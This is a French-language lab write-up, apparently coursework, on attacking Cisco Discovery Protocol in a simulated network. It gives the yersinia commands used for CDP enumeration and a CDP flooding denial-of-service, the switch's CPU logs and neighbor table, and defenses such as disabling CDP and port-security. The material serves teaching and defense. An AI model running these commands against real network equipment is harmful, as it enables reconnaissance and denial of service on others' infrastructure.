## Schéma du réseau

<img width="924" height="503" alt="20251011_11h27m13s_grim" src="https://github.com/user-attachments/assets/16411b8a-62e9-4756-9372-339987648b88" />

## Fonctionnement

 Le CDP (Cisco Discovery Protocol) tourne par défaut sur les appareils Cisco, et leur permet de cartographier leurs voisins et l'état des liens par l'envoi de paquets réguliers et le maintien d'une table des voisins. Il est possible d'exploiter ce protocole en envoyant des trames falsifiées, notamment pour récupérer des informations sur les équipements réseau, mais également par le fait que le traitement des trames CDP peut rapidement devenir gourmand pour le CPU des appareils.

## Questions

> 1. Vérifiez la connectivité de RED-01 en générant du trafic vers Internet.

```
root@RED-01:~# ping linux.org
PING linux.org (104.26.15.72) 56(84) bytes of data.
64 bytes from 104.26.15.72: icmp_seq=2 ttl=56 time=33.9 ms
64 bytes from 104.26.15.72: icmp_seq=3 ttl=56 time=34.0 ms
64 bytes from 104.26.15.72: icmp_seq=4 ttl=56 time=35.4 ms
64 bytes from 104.26.15.72: icmp_seq=5 ttl=56 time=35.2 ms
```

> 2. Lancez une capture Wireshark sur le lien du conteneur RED-01.

> 3. En utilisant yersinia (via le mode CDP) envoyez une trame CDP et attendez quelques instants.

```
root@RED-01:~# yersinia cdp -attack 0 -interface eth0
<*> Starting NONDOS attack sending CDP packet...
```

La capture nous affiche l'envoi de la trame CDP dans un premier temps, et quelques secondes plus tard arrive la réponse provenant de SW-01. Voici leurs contenu : 

Trame malveillante envoyée par RED-01            |  Trame légitime envoyée par SW-01
:-------------------------:|:-------------------------:
<img width="229" height="73" alt="20251012_15h40m24s_grim" src="https://github.com/user-attachments/assets/3389991a-1094-471d-bbb3-9f6e526d8e69" /> | <img width="753" height="492" alt="20251012_15h44m49s_grim" src="https://github.com/user-attachments/assets/bd84434c-e3f3-47a6-809d-4a9f9ce18681" />

> 4. Que pouvez-vous déduire des informations ?

Nous observons que la trame envoyée par `yersinia` est extrêmement rudimentaire et a pour unique but de déclencher une réponse de SW-01 qui peut nous donner de nombreuses informations intéressantes. Nous avons maintenant la certitude que CDP est activé sur le switch, mais nous détenons également ses noms d'hôte et de domaine, sa version IOS, son unique adresse IP (gestion), l'interface reliée à RED-01 ainsi que le VLAN natif. C'est une méthode d'énumération très simple mais assez efficace.

> 5. Réalisez une attaque de type CDP flooding.

```
root@RED-01:~# yersinia cdp -attack 1 -interface eth0
<*> Starting DOS attack flooding CDP table...
<*> Press any key to stop the attack <*>
```

Dès le lancement de l'attaque, nous pouvons observer des logs indiquant une surcharge du CPU au niveau du commutateur : 

```
-Traceback= 2419158z 9605E5z 989BFEz 989920z 98972Dz 9858B5z 9864EBz 98647Fz 9766BFz - Process "IOSv e1000", CPU hog, PC 0x00981D25

-Traceback= 2419158z 9605E5z 989BFEz 989920z 98972Dz 9858B5z 9864EBz 98647Fz 9766BFz - Process "IOSv e1000", CPU hog, PC 0x00981D25

-Traceback= 2419158z 9605E5z 989BFEz 989920z 98972Dz 9858B5z 9864EBz 98647Fz 9766BFz - Process "IOSv e1000", CPU hog, PC 0x00981D25
```

> 6. Que pouvez-vous déduire des commandes show processes cpu history et sh cdp neighbors?

```
SW-01#sh processes cpu history
      99999
      999997777777777777777777777777777777777777777788888777777777
  100 *****
   90 *****
   80 *****
   70 *****
   60 *****
   50 *****
   40 *****
   30 *****
   20 *****
   10 **********************************************************
     0....5....1....1....2....2....3....3....4....4....5....5....6
               0    5    0    5    0    5    0    5    0    5    0
               CPU% per second (last 60 seconds)
...
```

L'historique d'utilisation du CPU nous montre une utilisation de base vers 10%, qui a escaladé jusqu'aux 100% dans les 5 dernières secondes. Ce timing correspond évidemment à notre attaque de CDP Flooding, qui a manifestement consommé une énorme partie du temps de calcul du switch. Étant donné que l'attaque n'a duré que quelques secondes, il est plus intéressant d'observer l'impact à l'échelle des dernières secondes. Pour des attaques prolongées, il serait judicieux d'observer les résultats à l'échelle des minutes, voire des heures.

```
SW-01#sh cdp neighbors
Capability Codes: R - Router, T - Trans Bridge, B - Source Route Bridge
                  S - Switch, H - Host, I - IGMP, r - Repeater, P - Phone,
                  D - Remote, C - CVTA, M - Two-port Mac Relay

Device ID        Local Intrfce     Holdtme    Capability  Platform  Port ID
...
VV00000          Gig 0/2           229            R T B r yersinia  Eth 0
000NNNN          Gig 0/2           228            R B H r yersinia  Eth 0
RR00000          Gig 0/2           228          R T S H I yersinia  Eth 0
000RRRR          Gig 0/2           227             R B r  yersinia  Eth 0
RRRR000          Gig 0/2           226            R T B S yersinia  Eth 0
...
```

La table des voisins CDP comporte maintenant une très grande quantité d'appareils fictifs impersonnés par RED-01. Nous remarquons l'ID aléatoire, l'interface G0/2 effectivement relié à l'attaquant sur son port eth0, et la plateforme dénommée `yersinia`. C'est donc le traitement de toutes ces annonces de voisins qui posait problème au processeur.

> 7. Quelles sont les limitations de cette technique ?

Le CDP Flooding ne fonctionne évidemment que sur des appareils qui parlent le CDP. Bien qu'activé par défaut chez Cisco, il peut être désactivé, et l'appareil en question ne traitera simplement pas les trames CDP, et ne subira donc pas la surcharge provoquée par une telle attaque. De plus, CDP étant un protocole de couche 2, les trames ne sont pas routées, et une attaque de Flooding ne peut affecter que les appareils directement reliés.

> 8. Quel type d'attaque est réalisé ici ?

Puisque l'objectif de l'attaque est de saturer la puissance de calcul du switch afin d'empêcher qu'il effectue d'autres tâches, il s'agit bien d'un déni de service (DoS).

> 9. Comment se protéger ?

La solution la plus efficace est de désactiver CDP (globalement, pas uniquement sur les interfaces exposées) sur un maximum d'appareils afin de réduire la surface d'attaque. Dans le cas où certains appareils ont absolument besoin de CDP, la `port-security` est une contre-mesure qui peut réduire l'impact de l'attaque.